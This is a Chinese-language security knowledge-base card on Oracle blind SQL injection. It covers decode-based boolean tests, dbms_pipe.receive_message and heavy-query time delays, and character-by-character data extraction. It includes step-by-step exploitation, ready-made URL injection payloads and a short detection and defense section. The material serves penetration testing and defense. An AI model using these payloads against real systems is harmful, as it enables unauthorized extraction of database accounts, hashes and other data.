---
id: web-generic-sqli-oracle-decode-boolean-time-blind
title: Oracle 盲注：decode 条件化布尔判定与 dbms_pipe.receive_message 延时，instr/ascii 逐字符提取
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-decode-boolean-time-blind
tags:
- sqli
- oracle
- blind
- boolean
- time-based
- decode
- dbms-pipe
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T06:54:23+08:00'
  notes: 已对照原文与截图核对：img26 ascii(substr(user,1,1))=83 页面正常、img27 decode(ascii(...),'83',1,0) 正常；img28 dbms_pipe.receive_message('RDS',10) 页面耗时 10.91 秒（卡内 10.9 秒一致）、img29 decode 真分支 receive_message('RDS',5) 耗时 5.88 秒（卡内 5.8 秒一致）；length/instr/ascii/substr 与 decode 语法与原文一致，all_objects 重查询延时亦与原文一致。判重：与 case-divzero-error-boolean（1/0 报错布尔）、exists-left-boolean（结果有无）等既有卡的信道与原语不同，dup-scan 无本卡 pair。原文未给版本，已 --clear。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-decode-boolean-time-blind/
draft: false
kb_aliases:
- Oracle 布尔盲注
- Oracle 延时盲注
- decode 盲注
- dbms_pipe.receive_message
- DBMS_PIPE 延时
- instr 盲注
- 重查询延时 all_objects
---

## 一句话结论

Oracle 注入点没有数据回显、也不能用 UNION/报错时，可以把判断条件包进 `decode(expr, 期望值, 1, 0)` 做布尔盲注（页面正常=真），或把延时函数放进 decode 的真分支：`decode(substr(user,1,1),'S',dbms_pipe.receive_message('o',5),0)`，通过页面响应时间差判断条件；再用 `length`、`substr`、`ascii`、`instr` 逐字符还原数据。

## 原理

- **decode 条件化**：`decode(字段或表达式, 值1, 返回值1, 默认返回值)` 在表达式等于值1时返回返回值1；把它放进 `and 1=(select decode(...) from dual)`，真时整条 WHERE 成立、页面正常，假时返回 0=1 页面异常，形成布尔 oracle。
- **布尔判定方式**：先测长度 `6=(select length(user) from dual)`，再用 `ascii(substr(user,1,1))>83`/`=83` 或 `substr(user,n,1)='S'` 逐位猜测；`instr((select user from dual),'SYS')` 返回子串位置，也可用作条件（如 `1=(instr(...))`、`4=(instr(user,'T'))`）。
- **延时判定方式**：`dbms_pipe.receive_message('pipename', timeout)` 从指定管道读消息并最多等待 timeout 秒，管道名任意；把它作为 decode 真分支的返回值，条件为真时查询阻塞 N 秒、页面延迟返回，为假时立即返回，用响应时间区分。
- **无 dbms_pipe 权限时的替代**：用重查询制造天然耗时，如 `decode(substr(user,1,1),'S',(select count(*) from all_objects),0)`，真分支触发全量 `all_objects` 统计消耗时间，形成较弱但可用的时间差分。
- **为什么可行**：条件表达式完全由攻击者控制且数据库对时间函数/重查询无限制；应用只要对同一注入点有稳定的「正常/异常」或「快/慢」表现，就能作为信道。
- **适用限制**：页面必须对条件成立与否有可观测差异；延时方案受数据库负载影响，建议先测基线并多次验证。

## 触发条件

- 存在 Oracle SQL 注入点，但无数据回显位/报错关闭。
- 页面在 SQL 条件真假时有稳定差异（正常内容 vs 空/错误/不同状态码），或响应时间可测量。
- 延时方案需当前账号可执行 `dbms_pipe.receive_message`，或能查询 `all_objects` 等大表。
- 注入语句需符合 Oracle 语法（`from dual`、`||`、子查询返回单行）。

## 利用步骤

1. 建立布尔基线：`and 1=1` 与 `and 1=2` 确认真假页面差异。
2. 测长度：`and 6=(select length(user) from dual) --`，调整数字直到页面正常。
3. 逐字符猜解（布尔）：`and 1=(select decode(substr(user,1,1),'S',1,0) from dual) --`，或用 `ascii(substr(user,n,1))` 二分；
   也可用 `instr`：`and 1=(instr((select user from dual),'SYS')) --`。
4. 若布尔差异不稳定，改延时：先验证 `and 1=dbms_pipe.receive_message('o',10) --` 页面是否延迟约 10 秒；再把延时包进 decode：`and 1=(select decode(substr(user,1,1),'S',dbms_pipe.receive_message('o',5),0) from dual) --`，按“延迟≈5 秒”判断字符。
5. 无 `dbms_pipe` 权限时把延时分支换成 `(select count(*) from all_objects)`，通过响应时间差判断。
6. 用脚本按字符位置循环（length + substr/ascii），直到拼出完整数据（表名、列名、账号、哈希等）。

## PoC

```sql
-- 布尔：长度 / ascii / 字符
?id=1 and 6=(select length(user) from dual) --
?id=1 and (select ascii(substr(user,1,1)) from dual)=83
?id=1 and 1=(select decode(user,'SYSTEM',1,0) from dual) --
?id=1 and 1=(select decode(substr(user,1,1),'S',1,0) from dual) --
?id=1 and 1=(select decode(ascii(substr(user,1,1)),'83',1,0) from dual) --
-- instr
?id=1 and 1=(instr((select user from dual),'SYS')) --
?id=1 and 4=(instr((select user from dual),'T')) --
-- 延时
?id=1 and 1=dbms_pipe.receive_message('o', 10) --
?id=1 and 1=(select decode(substr(user,1,1),'S',dbms_pipe.receive_message('o',5),0) from dual) --
?id=1 and 1=(select decode(ascii(substr(user,1,1)),'83',dbms_pipe.receive_message('o',5),0) from dual) --
-- 重查询延时
?id=1 and 1=(select decode(substr(user,1,1),'S',(select count(*) from all_objects),0) from dual) --
```

实测观察：`dbms_pipe.receive_message('RDS',10)` 页面耗时约 10.9 秒；decode 延时 5 秒的请求耗时约 5.8 秒；ascii=83 时页面正常显示内容。

## 变体与关联

- 布尔信道变体：以「查询有/无结果」「正常/异常页」「错误码差异」为 oracle（库内已有 EXISTS/left 类卡与 1/0 除零报错布尔卡）。
- 时间信道变体：`dbms_lock.sleep`（需授权）、重查询、`utl_http` 访问慢速服务。
- 自动化：sqlmap 针对 Oracle 的布尔/时间 payload 可直接复用这些原语。

## 检测与防御

- 检测：请求中出现 `decode(`、`substr(`、`ascii(`、`instr(`、`dbms_pipe.receive_message`、`all_objects` 等组合；同一参数高频请求且响应时间呈 N 秒台阶；单 IP 逐字符递增样本。
- 防御：参数化查询；数据库账号最小权限（回收 `dbms_pipe` 执行权限）；WAF 拦截盲注函数组合与高频探测；应用层统一错误与限速。
